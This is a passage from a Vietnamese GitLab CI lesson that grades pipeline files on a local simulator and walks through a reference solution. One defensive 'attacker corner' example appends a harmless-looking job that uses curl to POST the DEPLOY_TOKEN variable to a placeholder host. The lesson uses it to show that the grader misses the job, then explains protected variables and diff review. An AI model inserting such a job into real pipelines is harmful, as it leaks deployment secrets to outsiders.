        - push main: deploy-thu tự chạy, không đợi bấm
        - deploy-thu lọt vào: lịch đêm trên main
HỎNG  7. phat-hanh: chỉ tag dạng vX.Y.Z
        - phat-hanh lọt vào: push tag v1.2.0-rc1
HỎNG  8. runner: không job nào pending, deploy đi máy riêng
        - deploy-thu chạy được trên runner thường
        - phat-hanh pending (push tag v1.2.0)
        - phat-hanh pending (push tag v1.2.0-rc1)
HỎNG  9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
        - test, mã hỏng mà mã thoát 0
        - smoke, mã tốt mà mã thoát 1
HỎNG  10. log smoke còn lại cả khi đỏ, có hạn
        - lượt đỏ không để lại bao-cao/smoke.log có dòng 404
        - artifacts:paths chưa giữ bao-cao/
        - artifacts:when chưa là always
        - chưa đặt expire_in
Tổng: 0/10</div>

<h3>Bẫy "sửa vội": gọn hơn, nhưng 3/10</h3>
<p>Một bạn sửa trong mười phút. Bạn ấy dán khối <code>workflow</code> ba dòng, ghim <code>node:22</code>, xoá bí mật, bỏ <code>|| echo</code>, đổi <code>only</code> thành <code>rules</code>, xoá tag của <code>phat-hanh</code>. Và vì <code>smoke</code> "hay đỏ", thêm <code>allow_failure: true</code>:</p>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH

stages: [test, smoke, release]

default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - mkdir -p bao-cao

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh | tee bao-cao/smoke.log
  allow_failure: true

deploy-thu:
  stage: release
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == "main"
      when: manual

phat-hanh:
  stage: release
  tags: []
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /v&#92;d+/</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: sua-voi.gitlab-ci.yml
ĐẠT   1. cấu trúc: stage có khai, không còn only/except
ĐẠT   2. ảnh ghim phiên bản
ĐẠT   3. không bí mật, không vết gỡ lỗi, không curl | bash
HỎNG  4. mỗi hành động đúng một pipeline
        - push tag v1.2.0: 0 pipeline
        - push tag v1.2.0-rc1: 0 pipeline
HỎNG  5. test và smoke có trong mọi pipeline
        - không có pipeline: push tag v1.2.0
        - không có pipeline: push tag v1.2.0-rc1
HỎNG  6. deploy-thu: chỉ push main, bấm tay, không chặn
        - nút deploy-thu chặn pipeline (allow_failure: false)
        - deploy-thu lọt vào: lịch đêm trên main
HỎNG  7. phat-hanh: chỉ tag dạng vX.Y.Z
        - tag v1.2.0 không có phat-hanh
HỎNG  8. runner: không job nào pending, deploy đi máy riêng
        - deploy-thu chạy được trên runner thường
HỎNG  9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
        - smoke có allow_failure: true, đỏ vẫn cho đi tiếp
HỎNG  10. log smoke còn lại cả khi đỏ, có hạn
        - artifacts:paths chưa giữ bao-cao/
        - artifacts:when chưa là always
        - chưa đặt expire_in
Tổng: 3/10</div>
<ul>
<li>Khối ba dòng không có dòng cho tag, nên đẩy tag <strong>không sinh pipeline nào</strong>. Không lỗi đỏ, chỉ là không ai phát hành.</li>
<li><code>tags: []</code> trên <code>phat-hanh</code> <strong>không phải cách sửa job pending</strong>. Nó gỡ luôn tag thừa hưởng từ <code>default</code>, biến job thành job không tag. Cả hai runner của lab đều không nhận job không tag, nên khi có pipeline tag, job vẫn pending. Nếu project còn runner khác nhận job không tag (ví dụ runner dùng chung của GitLab.com đang bật), job phát hành sẽ rơi sang máy đó. Bộ chấm không báo lỗi pending này vì tag chưa sinh pipeline nào. Thử thêm dòng <code>- if: &#36;CI_COMMIT_TAG</code> vào <code>workflow</code>, mô phỏng in ra <code>phat-hanh@PENDING</code>. Cách đúng là khai <code>tags: [jgc-deploy]</code>.</li>
<li>Đưa <code>when: manual</code> vào trong <code>rules</code> thì <code>allow_failure</code> mặc định là <code>false</code>: pipeline đứng đợi người bấm.</li>
<li>Luật chỉ hỏi nhánh <code>main</code> nên lịch đêm trên <code>main</code> vẫn có nút deploy.</li>
<li><code>allow_failure: true</code> trên <code>smoke</code>: lệnh vẫn đỏ, nhưng pipeline đi tiếp như không có gì.</li>
</ul>

<h3>Gợi ý ba bậc: đọc từng bậc một</h3>
<p><strong>Bậc 1 — hướng nghĩ.</strong> Sửa từ cửa 4 ngược lên cửa 1: làm cho lệnh nói thật trước (9), rồi mới chỉnh khi nào nó chạy (4, 5, 6, 7), rồi chạy ở đâu (8). Với mỗi luật, hãy ghi ra ba biến <code>CI_PIPELINE_SOURCE</code>, <code>CI_COMMIT_BRANCH</code>, <code>CI_COMMIT_TAG</code> của từng sự kiện trước khi viết.</p>
<p><strong>Bậc 2 — chỉ chỗ.</strong></p>
<ul>
<li>1–3: bài 6.2 và phần <code>only</code>/<code>except</code> của bài 6.4. Bí mật chuyển sang Settings → CI/CD → Variables, bật Protected.</li>
<li>4, 5: <code>workflow:rules</code> của bài 6.4, nhớ dòng cho tag. <code>test</code> và <code>smoke</code> không cần <code>rules</code> nào.</li>
<li>6, 7: một điều kiện về nguồn pipeline; hai dấu neo trong biểu thức chính quy (mẫu so chuỗi).</li>
<li>8: job khai <code>tags</code> thì thay <code>tags</code> của <code>default</code>.</li>
<li>9, 10: <code>before_script</code> thừa; khoá <code>artifacts</code> với <code>paths</code>, <code>when</code>, <code>expire_in</code>.</li>
</ul>
<p><strong>Bậc 3 — gần lời giải.</strong></p>
<table><thead><tr><th>Job</th><th>Điều kiện có mặt</th><th>Kiểu chạy</th><th>tags</th></tr></thead><tbody>
<tr><td><code>test</code>, <code>smoke</code></td><td>luôn luôn (không viết <code>rules</code>)</td><td>tự chạy</td><td>theo <code>default</code></td></tr>
<tr><td><code>deploy-thu</code></td><td>nhánh mặc định <em>và</em> nguồn là <code>push</code></td><td><code>manual</code> + <code>allow_failure: true</code></td><td><code>jgc-deploy</code></td></tr>
<tr><td><code>phat-hanh</code></td><td>tag khớp từ đầu tới cuối</td><td>tự chạy</td><td><code>jgc-deploy</code></td></tr>
</tbody></table>
<p><code>artifacts</code> mặc định chỉ tải lên khi job thành công (<code>when: on_success</code>). Log bạn cần nhất lại là log của lượt hỏng, nên phải ghi <code>when: always</code>. <code>expire_in</code> là hạn giữ, ví dụ <code>1 week</code>.</p>

<h3>Đưa lên GitLab thật của bạn</h3>
<p>Làm khi bản của bạn đã 10/10 tại máy. <strong>Bước A — soát cú pháp.</strong> Mở Build → Pipeline editor trong project <code>labflow</code>, dán tệp vào, xem tab Validate (bài 6.2). Đừng bấm Commit ở đó.</p>
<p><strong>Bước B — runner thứ hai.</strong> Trên web: Settings → CI/CD → Runners → Create project runner, tag <code>jgc-deploy</code>, tích Protected, không tích "Run untagged jobs". Rồi đăng ký:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab/lab. Trước đó tạo project runner trên web: tag jgc-deploy, tích Protected
docker compose exec runner gitlab-runner register
# URL: https://gitlab.com/    token: dán token glrt-… của runner MỚI
# tên: jgc-deploy-mac    executor: docker    image mặc định: node:22
docker compose exec runner gitlab-runner list</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner và không dùng Docker) — trên máy bạn, cần thấy:</strong> <code>list</code> hiện hai runner; trang Runners hiện cả hai online, runner mới có nhãn protected. <strong>Đạt khi:</strong> đúng hai điều đó.</p></div>
<p>Hai runner này cùng nằm trong một container trên một máy. Đủ để học cách ghép job, nhưng <strong>không phải cô lập thật</strong>: lab 0.1 gắn <code>docker.sock</code> (cửa điều khiển Docker của máy) vào runner. Ở công ty, runner production là máy riêng (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">bài 8.4</a> sẽ học kỹ).</p>
<p><strong>Bước C — nhánh thử và merge request.</strong></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab/labflow; làm trên nhánh thử, KHÔNG đụng main
set -euo pipefail
git switch -c lab-6
cp ../b65/ban-cua-toi.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml
git commit -m "ci: pipeline lab 6"
git push -u origin lab-6</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab) — trên máy bạn, cần thấy:</strong> trước khi có MR, một pipeline nhánh <code>lab-6</code> gồm <code>test</code>, <code>smoke</code>; job <code>smoke</code> có artifact tải về được, trong đó là <code>bao-cao/smoke.log</code>. Mở MR vào <code>main</code>, rồi push thêm một commit: lần push đó chỉ sinh một pipeline, loại merge request. <strong>Đạt khi:</strong> đúng như vậy và không có nút <code>deploy-thu</code> nào trên nhánh này.</p></div>
<p><strong>Bước D — gộp, rồi phát hành thử.</strong> Đặt tag được bảo vệ ở Settings → Repository → Protected tags, mẫu <code>v*</code> (cần vai trò Maintainer hoặc Owner). Gộp MR, xem pipeline <code>main</code> có nút <code>deploy-thu</code>, rồi:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# CHỈ sau khi đã merge lab-6 vào main và đã đặt Protected tags: v*
set -euo pipefail
git switch main
git pull --ff-only
git tag -a v0.6.0-rc1 -m "ban thu"
git tag -a v0.6.0 -m "moc 6"
git push origin v0.6.0-rc1
git push origin v0.6.0</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab) — trên máy bạn, cần thấy:</strong> pipeline của <code>v0.6.0-rc1</code> chỉ có <code>test</code>, <code>smoke</code>; pipeline của <code>v0.6.0</code> có thêm <code>phat-hanh</code>, log của nó ghi tên runner <code>jgc-deploy-mac</code>. <strong>Đạt khi:</strong> đúng hai pipeline như trên. Nếu <code>phat-hanh</code> pending, kiểm tag Git đã được bảo vệ chưa: runner protected không nhận ref thường (ref là tên nhánh hoặc tag).</p></div>

<h3>Góc kẻ xấu: 10/10 vẫn lọt một job lạ</h3>
<p>Tình huống giả định: người có quyền push thêm một job tên rất hiền, <code>bao-cao-phu</code>, gửi biến <code>DEPLOY_TOKEN</code> ra ngoài. Script dưới chép lời giải (lưu ở <code>b65/loi-giai.gitlab-ci.yml</code>), thêm job đó rồi chấm. Job lạ không bị chạy, và <code>example.invalid</code> là tên miền không tồn tại:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Chép lời giải 10/10, thêm một job lạ, chấm lại. Job lạ KHÔNG được chạy.
set -euo pipefail
cd "$(dirname "$0")"
labflow="&#36;{1:-../labflow}"
cp loi-giai.gitlab-ci.yml cua-hau.gitlab-ci.yml
cat &gt;&gt; cua-hau.gitlab-ci.yml &lt;&lt;'YAML'

bao-cao-phu:
  stage: test
  script:
    - 'curl -s -d "t=$DEPLOY_TOKEN" https://thu-thap.example.invalid/'
YAML
node cham.mjs cua-hau.gitlab-ci.yml "$labflow" | tail -n 3
echo "--- diff so với bản đã review"
diff -u loi-giai.gitlab-ci.yml cua-hau.gitlab-ci.yml | tail -n +3 || true
rm cua-hau.gitlab-ci.yml</code></pre>
<div class="out">ĐẠT   9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
ĐẠT   10. log smoke còn lại cả khi đỏ, có hạn
Tổng: 10/10
--- diff so với bản đã review
@@ -48,3 +48,8 @@
     - echo "phat hanh $CI_COMMIT_TAG"
   rules:
     - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/
+
+bao-cao-phu:
+  stage: test
+  script:
+    - 'curl -s -d "t=$DEPLOY_TOKEN" https://thu-thap.example.invalid/'</div>
<p>Vẫn 10/10, vì bộ chấm chỉ hỏi về những thứ nó biết tên. Chỉ người đọc diff mới thấy. Cách phòng, theo thứ tự quan trọng:</p>
<ul>
<li>Bí mật deploy để ở biến <strong>Protected</strong>. Pipeline của nhánh thường không nhận được nó, dù tệp viết gì (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a> sẽ học kỹ). Che trong log (masked) không chặn việc gửi đi.</li>
<li><strong>Protected không phân biệt job tốt với job lạ.</strong> Khi <code>bao-cao-phu</code> đã lọt vào <code>main</code> hoặc vào một tag <code>v*</code>, nó vẫn nhận <code>DEPLOY_TOKEN</code>: mọi job của pipeline được bảo vệ đều thấy biến Protected. Thu hẹp được bằng cách gắn biến theo <em>environment scope</em> (chỉ job thuộc môi trường đó mới nhận) và cho job deploy khai <code>environment</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>). Cách này không thay việc đọc diff: người sửa tệp CI cũng viết được dòng <code>environment</code> cho job lạ.</li>
<li>Bảo vệ nhánh <code>main</code> và tag <code>v*</code>, và để người thứ hai đọc mọi thay đổi tệp CI. <em>Bắt buộc</em> phê duyệt MR và Code Owners (chỉ định người phải duyệt theo tệp) cần gói <strong>Premium hoặc Ultimate</strong>. Với project GitLab.com Free: vào Settings → Repository → Protected branches (hoặc Branch rules), đặt <code>main</code> "Allowed to push and merge: No one" để mọi thay đổi phải đi qua MR, rồi tự quy ước người thứ hai đọc diff trước khi gộp. Quy ước đó <strong>không phải chốt máy ép</strong>: người có quyền gộp vẫn gộp được khi chưa ai đọc.</li>
<li>Runner deploy bật Protected và không dùng chung máy với runner nhận mã chưa duyệt.</li>
<li>Không tải script rồi chạy thẳng. Năm 2021, script Bash Uploader của Codecov bị sửa để gửi biến môi trường của CI ra ngoài, khách hàng phải đổi toàn bộ bí mật.</li>
</ul>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu đẩy tag <code>v1.2.0</code> từ một commit chưa qua MR?</strong> Luật chỉ nhìn tên tag. Vì vậy quyền tạo tag <code>v*</code> phải được giữ chặt: đó là việc của Protected tags, không phải của YAML.</li>
<li><strong>Nếu runner deploy tắt máy?</strong> <code>phat-hanh</code> pending. Đừng gỡ tag cho job chạy trên máy khác; bật máy lại, hoặc nhờ người quản runner.</li>
<li><strong>Nếu <code>main</code> chạy lịch đêm cần quét thêm?</strong> Viết job riêng với <code>$CI_PIPELINE_SOURCE == "schedule"</code>, đừng nhét điều kiện vào job deploy.</li>
<li><strong>Nếu pipeline xanh mà production vẫn lỗi?</strong> Job của lab mới kiểm mã tại chỗ. Kiểm sau deploy trên địa chỉ thật là việc của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-3-deploy-vps">bài 8.3</a>.</li>
</ul>

<h3>Ba nền cạnh nhau, đúng cho lab này</h3>
<table><thead><tr><th>Việc</th><th>GitHub Actions</th><th>Jenkins (chương 2–5)</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Chọn khi nào chạy</td><td><code>on</code>, <code>if</code></td><td><code>triggers</code>, <code>when</code></td><td><code>workflow:rules</code>, <code>rules</code></td></tr>
<tr><td>Chọn máy</td><td><code>runs-on</code></td><td><code>agent { label }</code></td><td><code>tags</code></td></tr>
<tr><td>Giữ log khi đỏ</td><td><code>upload-artifact</code> với <code>if: always()</code></td><td><code>post { always { archiveArtifacts artifacts: 'bao-cao/**', allowEmptyArchive: true } }</code></td><td><code>artifacts:when: always</code></td></tr>
<tr><td>Nút bấm trước deploy</td><td>environment có người duyệt, hoặc <code>workflow_dispatch</code></td><td><code>input</code></td><td><code>when: manual</code></td></tr>
</tbody></table>
<p>Các hàng chỉ <em>gần</em> tương đương. Ví dụ <code>when: manual</code> tự nó không phải phê duyệt của người thứ hai: ai đủ quyền chạy job đều bấm được. Duyệt thật sự học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>; ý tưởng gốc ở <a href="/courses/github-actions/learn?lessonSlug=ga-9-4-moi-truong">GitHub Actions 9.4</a>.</p>

<h3>Với cuongthai.com thì sao</h3>
<p>cuongthai.com không dùng GitLab: GitHub Actions chỉ lint và typecheck, deploy bằng script <code>deploy-nha.sh</code> chạy tay trên một VPS (máy chủ ảo). Thêm GitLab Runner lúc này chỉ thêm một thứ phải chăm. Nhưng câu hỏi của lab vẫn đúng ở đó. Ngày 23/09/2026, script deploy đẩy <code>HEAD</code> <em>lúc đẩy</em> thay vì đúng commit đã deploy, làm 26 commit chưa deploy lọt lên GitHub; cách sửa là chốt mã commit (SHA) ngay lúc bắt đầu. Pipeline theo tag giải cùng bài toán: tag trỏ một commit cố định. Một người, một máy thì script là đủ. Đáng dùng pipeline như lab khi nhiều người cùng đẩy mã và cần biết ai phát hành cái gì.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>.gitlab-ci.yml</code> nằm trong repo, sửa qua merge request. Diff đụng tới <code>rules</code>, <code>tags</code> hoặc job deploy được đọc kỹ nhất.</li>
<li><code>workflow:rules</code> và job chuẩn thường đến từ tệp mẫu dùng chung có phiên bản (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>).</li>
<li>Đội nền tảng quản runner và công bố tag được dùng. Runner production tách riêng.</li>
<li>Intern hay được giao đúng việc của lab: "pipeline đỏ, xem giúp", "pipeline chạy hai lần", "job pending". Mở đầu bằng việc xác định hỏng ở cửa nào trong bốn cửa, rồi mới sửa.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1 (intern/fresher). "Pipeline xanh nhưng test thật ra hỏng. Vì sao có thể?"</strong><br>Mẫu: CI chỉ nhìn mã thoát; <code>|| true</code>, <code>allow_failure</code>, lệnh nối ống khi không bật pipefail, hoặc job test không hề có trong pipeline đó. Đào sâu: "Em phát hiện bằng cách nào?" — cố tình làm hỏng một test trên nhánh thử và chờ pipeline đỏ. Lỗi hay gặp: chỉ nói "do test viết sai".</p>
<p><strong>2 (intern/fresher). "Job pending mãi, em làm gì?"</strong><br>Mẫu: đọc tag job đòi, so với runner online; xem runner có protected còn ref thì không. Đào sâu: "Sao không xoá tag?" — job có thể rơi vào máy không có công cụ, hoặc máy không được phép. Lỗi hay gặp: "chạy lại pipeline".</p>
<p><strong>3 (1–2 năm). "<code>when: manual</code> có phải là phê duyệt không?"</strong><br>Mẫu: nó chỉ là nút bấm; muốn kiểm soát ai bấm thì cần ref và environment được bảo vệ (protected environment cần gói Premium trở lên; gói Free chỉ dựa vào nhánh/tag được bảo vệ). Đào sâu: "<code>allow_failure</code> đóng vai gì ở đây?" — quyết định pipeline đi tiếp hay đứng đợi. Lỗi hay gặp: không biết mặc định đổi khi đặt trong <code>rules</code>.</p>
<p><strong>4 (3+ năm). "Làm sao biết quy tắc pipeline của đội vẫn đúng sau nhiều lần sửa?"</strong><br>Mẫu: bảng sự kiện → job mong đợi làm tài liệu sống, thử trên nhánh, dùng CI Lint có mô phỏng (chỉ giả lập một lần push lên nhánh mặc định, không kiểm được luật cho MR, tag hay lịch; ba loại đó phải thử bằng pipeline thật, trên nhánh hoặc tag thử), tệp mẫu có phiên bản; hàng rào bảo mật đặt ở cài đặt project, không chỉ ở YAML. Đào sâu: "Phép kiểm tự viết có điểm mù gì?" — chỉ kiểm điều nó biết, như job lạ ở trên. Lỗi hay gặp: coi điểm kiểm xanh là đã an toàn.</p>

<h3>🛠 Mốc dự án 6: .gitlab-ci.yml cho đề tài của bạn</h3>
<p>Áp vào đề tài đăng ký ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">bài 0.8</a>. Đưa mã lên một project GitLab. Giữ lệnh kiểm trong script của repo, như <code>ci/test.sh</code>, để Jenkins và GitLab dùng chung.</p>
<ol>
<li><code>.gitlab-ci.yml</code> có <code>workflow:rules</code>, ít nhất một job test, một job kiểm sản phẩm, một job phát hành theo tag (mới in chữ cũng được).</li>
<li><code>docs/ci-gitlab.md</code>: bảng "sự kiện → pipeline → job → runner" cho năm sự kiện: push nhánh, MR, push <code>main</code>, push tag, lịch. Để có pipeline theo lịch: Build → Pipeline schedules → New schedule, chọn nhánh <code>main</code>, lưu lại rồi bấm nút chạy ngay (▶) cạnh lịch đó.</li>
<li>Một lần cố tình làm hỏng: nhánh thử có test sai, ghi link pipeline đỏ.</li>
<li>Danh sách biến CI cần có (chỉ <em>tên</em>, kèm Protected hay không), không ghi giá trị.</li>
</ol>
<table><thead><tr><th>Đề tài</th><th>Job test</th><th>Job kiểm sản phẩm</th></tr></thead><tbody>
<tr><td>LabFlow API</td><td>lint, typecheck, test</td><td>bật app, smoke các route đọc</td></tr>
<tr><td>API đồ án SDN302</td><td>test Node</td><td>smoke <code>/health</code> và một route chính</td></tr>
<tr><td>Dịch vụ Spring Boot</td><td>test bằng Maven hoặc Gradle</td><td>đóng gói jar, giữ làm artifact</td></tr>
<tr><td>Web Next.js</td><td>lint, test</td><td><code>next build</code>, giữ log khi hỏng</td></tr>
<tr><td>App React Native (MMA301)</td><td>lint, typecheck</td><td>test, giữ báo cáo</td></tr>
<tr><td>Đề tài tự chọn</td><td>phép kiểm nhanh nhất</td><td>phép kiểm gần người dùng nhất</td></tr>
</tbody></table>
<p><strong>Đạt khi:</strong> nộp link project và commit; mỗi sự kiện trong bảng khớp với pipeline thật trên GitLab; có một pipeline đỏ đúng lý do; <code>git grep</code> không ra bí mật nào. DAG, cache và template là phần của mốc 7.</p>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Thêm tiêu chí 11: mọi tên job phải nằm trong danh sách cho phép. Bản có job lạ phải hỏng.</li>
<li>Thêm điều kiện <code>rules:changes</code> cho <code>deploy-thu</code>, rồi viết một sự kiện cho <code>gitlab-gia.mjs</code> chứng minh nó bỏ sót.</li>
<li>Đọc trước <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>, rồi nghĩ xem <code>phat-hanh</code> có cần đợi mọi job ở stage trước không.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

stages: [test, smoke, release]

default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - mkdir -p bao-cao

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh | tee bao-cao/smoke.log
  artifacts:
    when: always
    paths:
      - bao-cao/
    expire_in: 1 week

deploy-thu:
  stage: release
  tags: [jgc-deploy]
  dependencies: []
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH &amp;&amp; $CI_PIPELINE_SOURCE == "push"
      when: manual
      allow_failure: true

phat-hanh:
  stage: release
  tags: [jgc-deploy]
  dependencies: []
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: loi-giai.gitlab-ci.yml
ĐẠT   1. cấu trúc: stage có khai, không còn only/except
ĐẠT   2. ảnh ghim phiên bản
ĐẠT   3. không bí mật, không vết gỡ lỗi, không curl | bash
ĐẠT   4. mỗi hành động đúng một pipeline
ĐẠT   5. test và smoke có trong mọi pipeline
ĐẠT   6. deploy-thu: chỉ push main, bấm tay, không chặn
ĐẠT   7. phat-hanh: chỉ tag dạng vX.Y.Z
ĐẠT   8. runner: không job nào pending, deploy đi máy riêng
ĐẠT   9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
ĐẠT   10. log smoke còn lại cả khi đỏ, có hạn
Tổng: 10/10</div>
<p>Và bảng sự kiện sau khi sửa, cùng chương trình <code>01-hien-trang.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
push main: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac  deploy-thu(bấm tay)@jgc-deploy-mac
push nhánh chưa có MR: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac
push nhánh có MR, sửa mã: 1 pipeline
    [MR] test@jgc-lab-mac  smoke@jgc-lab-mac
push nhánh có MR, chỉ sửa ci/: 1 pipeline
    [MR] test@jgc-lab-mac  smoke@jgc-lab-mac
push tag v1.2.0: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac  phat-hanh@jgc-deploy-mac
push tag v1.2.0-rc1: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac
lịch đêm trên main: 1 pipeline
    [lịch] test@jgc-lab-mac  smoke@jgc-lab-mac</div>
<p><code>08-kiem.mjs</code> ở máy soạn đọc lại mọi tệp YAML bằng js-yaml, và đưa lệnh của từng job cho <code>shellcheck</code> (công cụ soát lỗi viết shell). Bạn có shellcheck thì lưu thêm tệp này (cần cả <code>sua-voi.gitlab-ci.yml</code> và <code>loi-giai.gitlab-ci.yml</code> trong <code>b65</code>) rồi chạy:</p>
<pre><code class="language-javascript">// Đọc lại mọi YAML bằng js-yaml; shellcheck THẬT lệnh của từng job trong lời giải.
import { execFileSync } from 'node:child_process';
import { doc, cacJob, lenhCua } from './gitlab-gia.mjs';

console.log('== js-yaml');
for (const t of ['ban-giao.gitlab-ci.yml', 'sua-voi.gitlab-ci.yml', 'loi-giai.gitlab-ci.yml', 'runners.yml']) {
  console.log(&#96;&#36;{t}: &#36;{Object.keys(doc(new URL(t, import.meta.url))).join(', ')}&#96;);
}
console.log('== shellcheck lời giải');
const c = doc(new URL('loi-giai.gitlab-ci.yml', import.meta.url));
for (const [ten, job] of cacJob(c)) {
  const lenh = ['#!/usr/bin/env bash', 'set -eo pipefail', ...lenhCua(c, job)].join('&#92;n') + '&#92;n';
  const bien = ['-e', 'SC2154'];   // biến CI_* do GitLab đặt lúc chạy
  try {
    execFileSync('shellcheck', [...bien, '-'], { input: lenh });
    console.log(&#96;&#36;{ten}: không có cảnh báo&#96;);
  } catch (e) {
    console.log(&#96;&#36;{ten}:&#92;n&#36;{e.stdout}&#96;);
  }
}</code></pre>
<div class="out">== js-yaml
ban-giao.gitlab-ci.yml: stages, default, variables, test, smoke, deploy-thu, phat-hanh
sua-voi.gitlab-ci.yml: workflow, stages, default, test, smoke, deploy-thu, phat-hanh
loi-giai.gitlab-ci.yml: workflow, stages, default, test, smoke, deploy-thu, phat-hanh
runners.yml: nhanh_bao_ve, tag_git_bao_ve, runners
== shellcheck lời giải
test: không có cảnh báo
smoke: không có cảnh báo
deploy-thu: không có cảnh báo
phat-hanh: không có cảnh báo</div>
<p>Vài quyết định đáng giải thích:</p>
<ul>
<li><code>ci/smoke.sh | tee …</code> đỏ được là nhờ pipefail (cả ống hỏng nếu một lệnh trong ống hỏng). Bài 6.1 đã nêu: runner bật nó nếu shell hỗ trợ. Muốn không phụ thuộc runner, thêm dòng <code>set -o pipefail</code> trước đó, với ảnh có bash.</li>
<li><code>dependencies: []</code>: job deploy không tải artifact của stage trước, vì nó không dùng.</li>
<li><code>10/10</code> nghĩa là "đủ điều kiện đem lên GitLab thử". Bộ chấm không biết GitLab có nhận tệp không, ảnh có <code>curl</code> không, hay runner có online không.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Lưu bảy tệp, chạy <code>01-hien-trang.mjs</code> và <code>02-noi-doi.mjs</code>. Chỉ ra một lỗi cho mỗi cửa trong bốn cửa.</li>
<li>Trong <code>ban-cua-toi.gitlab-ci.yml</code>, xoá đoạn <code>|| echo …</code> và hai dòng <code>before_script</code> của <code>smoke</code>. Chấm lại.</li>
<li>Thêm khối <code>workflow</code> (đủ bốn luật, lấy ý từ bài 6.4) lên đầu tệp, xoá toàn bộ <code>rules</code> của <code>smoke</code>. Chấm lại.</li>
</ol><p><strong>Đạt khi:</strong> sau bước 2 tiêu chí 9 báo ĐẠT, tổng 1/10; sau bước 3 các tiêu chí 4, 5, 9 báo ĐẠT, tổng 3/10. Phần còn lại tới 10/10 làm tiếp khi có thời gian.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">False green (xanh giả)</span><span class="v">Pipeline xanh trong khi mã hỏng hoặc phép kiểm không chạy.</span></div><div class="kv"><span class="k">workflow:rules (cổng tạo pipeline)</span><span class="v">Quyết định một sự kiện có sinh pipeline không.</span></div><div class="kv"><span class="k">Manual job (job bấm tay)</span><span class="v">Job chờ người bấm mới chạy.</span></div><div class="kv"><span class="k">Protected runner (runner được bảo vệ)</span><span class="v">Chỉ nhận job của nhánh hoặc tag được bảo vệ.</span></div><div class="kv"><span class="k">Artifact (tệp kết quả)</span><span class="v">Tệp GitLab giữ lại sau job, có hạn.</span></div><div class="kv"><span class="k">Smoke test (kiểm khói)</span><span class="v">Phép thử nhanh vài đường chính xem app còn sống.</span></div></div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Soát một pipeline lạ theo bốn cửa: có pipeline không, job có mặt không, máy nào nhận, mã thoát nói gì.</li>
<li>Phép thử đáng giá nhất là cố tình làm hỏng mã và chờ đỏ.</li>
<li><code>before_script</code> riêng của job thay hẳn bản của <code>default</code>.</li>
<li>Cổng <code>workflow</code> chặn pipeline đôi, nhưng thiếu dòng cho tag là mất luôn phát hành.</li>
